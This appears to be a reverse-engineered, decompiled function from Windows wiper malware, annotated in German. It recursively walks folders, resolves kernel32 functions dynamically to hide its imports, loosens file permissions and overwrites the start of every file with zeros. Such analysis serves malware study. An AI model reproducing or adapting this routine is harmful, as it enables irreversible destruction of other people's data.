
/*
Das Programm durchläuft rekursiv alle Pfade im übergebenen Pfad und sucht mit FindFirstFileA die erste Datei
Wenn die Zugriffsrechte Fehlen, dann werden sie angepasst
Sonst öffnen der Datei, Größe abfragen
Maximal 0xA00000 Bytes mit Nullen überschreiben
Bei unterordnen die nicht . oder .. oder Versteckt/Systemattribut Verzeichnis sind Rechte anpassen und rekursiv fortsetzen
*/

void __cdecl FUN_ÜberschreibenVonAnfangAllerFilesInOrdnernUndUnterordner(char *path)

{
  code *CreateFileFunction;
  code *GetFileSizeFunction;
  code *SetFilePointerFunction;
  code *WriteFileFunction;
  code *LocalFreeFunction;
  code *CloseHandleFunction;
  int FileHandle;
  int RechteErfolgreichGesetzt;
  uint unteren32BitsDerFileGroesse;
  undefined4 SpeicherFürGeschreibeneBytes;
  int HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt;
  int BuffermitFileSizeUndNullenInitialisiert;
  code *FindNextFileFunction;
  code *LocalAllocFunction;
  code *FindCloseFunction;
  char \-string [4];
  char CreateFileAString [12];
  char CloseHandleString [12];
  char *-string [4];
  char GetFileSizeString [12];
  WIN32_FIND_DATAA WinFindDataStructure;
  char KopiePfad+\ [1044];
  code *FindFirstFileA-Function;
  char FindNextFileString [14];
  undefined1 zusammengesetzterPfad [1040];
  char SetFilePointerString [15];
  char LocalFreeString [10];
  char FindFirstFileAString [15];
  char LocalAllocString [11];
  char kernel32dllString [26];
  char FilePath [1044];
  char WriteFileString [10];
  char FindCloseString [10];
  
  *-string[0] = '*';
  *-string[1] = 0;
  \-string[0] = '\\';
  \-string[1] = 0;
  FUN_CombineParam2undParam3inParam1((int)KopiePfad+\,path,\-string);
  FUN_CombineParam2undParam3inParam1((int)zusammengesetzterPfad,KopiePfad+\,*-string);
  FindFirstFileA-Function = (code *)0x0;
  builtin_strncpy(FindFirstFileAString,"FindFirstFileA",0xf);
  kernel32dllString[0] = 'k';
  kernel32dllString[1] = '\0';
  kernel32dllString[2] = 'e';
  kernel32dllString[3] = '\0';
  kernel32dllString[4] = 'r';
  kernel32dllString[5] = '\0';
  kernel32dllString[6] = 'n';
  kernel32dllString[7] = '\0';
  kernel32dllString[8] = 'e';
  kernel32dllString[9] = '\0';
  kernel32dllString[10] = 'l';
  kernel32dllString[0xb] = '\0';
  kernel32dllString[0xc] = '3';
  kernel32dllString[0xd] = '\0';
  kernel32dllString[0xe] = '2';
  kernel32dllString[0xf] = '\0';
  kernel32dllString[0x10] = '.';
  kernel32dllString[0x11] = '\0';
  kernel32dllString[0x12] = 'd';
  kernel32dllString[0x13] = '\0';
  kernel32dllString[0x14] = 'l';
  kernel32dllString[0x15] = '\0';
  kernel32dllString[0x16] = 'l';
  kernel32dllString[0x17] = '\0';
  kernel32dllString[0x18] = '\0';
  kernel32dllString[0x19] = '\0';
  FindFirstFileA-Function =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)FindFirstFileAString);
  FindNextFileFunction = (code *)0x0;
  builtin_strncpy(FindNextFileString,"FindNextFileA",0xe);
  FindNextFileFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)FindNextFileString);
  builtin_strncpy(CreateFileAString,"CreateFileA",0xc);
  CreateFileFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)CreateFileAString);
  builtin_strncpy(GetFileSizeString,"GetFileSize",0xc);
  GetFileSizeFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)GetFileSizeString);
  LocalAllocFunction = (code *)0x0;
  builtin_strncpy(LocalAllocString,"LocalAlloc",0xb);
  LocalAllocFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)LocalAllocString);
  builtin_strncpy(SetFilePointerString,"SetFilePointer",0xf);
  SetFilePointerFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)SetFilePointerString);
  builtin_strncpy(WriteFileString,"WriteFile",10);
  WriteFileFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)WriteFileString);
  builtin_strncpy(LocalFreeString,"LocalFree",10);
  LocalFreeFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)LocalFreeString);
  builtin_strncpy(CloseHandleString,"CloseHandle",0xc);
  CloseHandleFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)CloseHandleString);
  FindCloseFunction = (code *)0x0;
  builtin_strncpy(FindCloseString,"FindClose",10);
  FindCloseFunction =
       (code *)FUN_ReturnPointerZuÜbergebenerFunktionAusÜbergebenemDll
                         ((ushort *)kernel32dllString,(byte *)FindCloseString);
  FileHandle = (*FindFirstFileA-Function)(zusammengesetzterPfad,&WinFindDataStructure);
  if (FileHandle != -1) {
    do {
      if ((WinFindDataStructure.dwFileAttributes & 0x10) == 0) {
        FUN_CombineParam2undParam3inParam1((int)KopiePfad+\,path,\-string);
        FUN_CombineParam2undParam3inParam1((int)FilePath,KopiePfad+\,WinFindDataStructure.cFileName)
        ;
        RechteErfolgreichGesetzt = FUN_SetzeLesenFuerAlleAllesFuerAdminsFuerPath(FilePath);
        if ((RechteErfolgreichGesetzt != 0) &&
           (HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt =
                 (*CreateFileFunction)(FilePath,0xc0000000,3,0,3,0x80,0),
           HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt != -1)) {
          unteren32BitsDerFileGroesse =
               (*GetFileSizeFunction)
                         (HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt,0);
          if (0xa00000 < unteren32BitsDerFileGroesse) {
            unteren32BitsDerFileGroesse = 0xa00000;
          }
          SpeicherFürGeschreibeneBytes = 0;
          BuffermitFileSizeUndNullenInitialisiert =
               (*LocalAllocFunction)(0x40,unteren32BitsDerFileGroesse);
          FUN_InitializeSizeWithZeros
                    (BuffermitFileSizeUndNullenInitialisiert,unteren32BitsDerFileGroesse);
          (*SetFilePointerFunction)
                    (HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt,0,0,0);
          (*WriteFileFunction)
                    (HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt,
                     BuffermitFileSizeUndNullenInitialisiert,unteren32BitsDerFileGroesse,
                     &SpeicherFürGeschreibeneBytes,0);
          (*LocalFreeFunction)(BuffermitFileSizeUndNullenInitialisiert);
          (*CloseHandleFunction)
                    (HandleAufFileMitGenericReadAndWriteRechtenDerKeineNeuenFilesErstellt);
        }
      }
      else if ((((WinFindDataStructure.cFileName[0] != '.') ||
                ((WinFindDataStructure.cFileName[1] != '\0' &&
                 (WinFindDataStructure.cFileName[1] != '.')))) &&
               ((WinFindDataStructure.dwFileAttributes & 2) == 0)) &&
              ((WinFindDataStructure.dwFileAttributes & 4) == 0)) {
        FUN_CombineParam2undParam3inParam1((int)KopiePfad+\,path,\-string);
        FUN_CombineParam2undParam3inParam1((int)FilePath,KopiePfad+\,WinFindDataStructure.cFileName)
        ;
        FUN_SetzeLesenFuerAlleAllesFuerAdminsFuerPath(FilePath);
        FUN_ÜberschreibenVonAnfangAllerFilesInOrdnernUndUnterordner(FilePath);
      }
      RechteErfolgreichGesetzt = (*FindNextFileFunction)(FileHandle,&WinFindDataStructure);
    } while (RechteErfolgreichGesetzt != 0);
    (*FindCloseFunction)(FileHandle);
  }
  return;
}

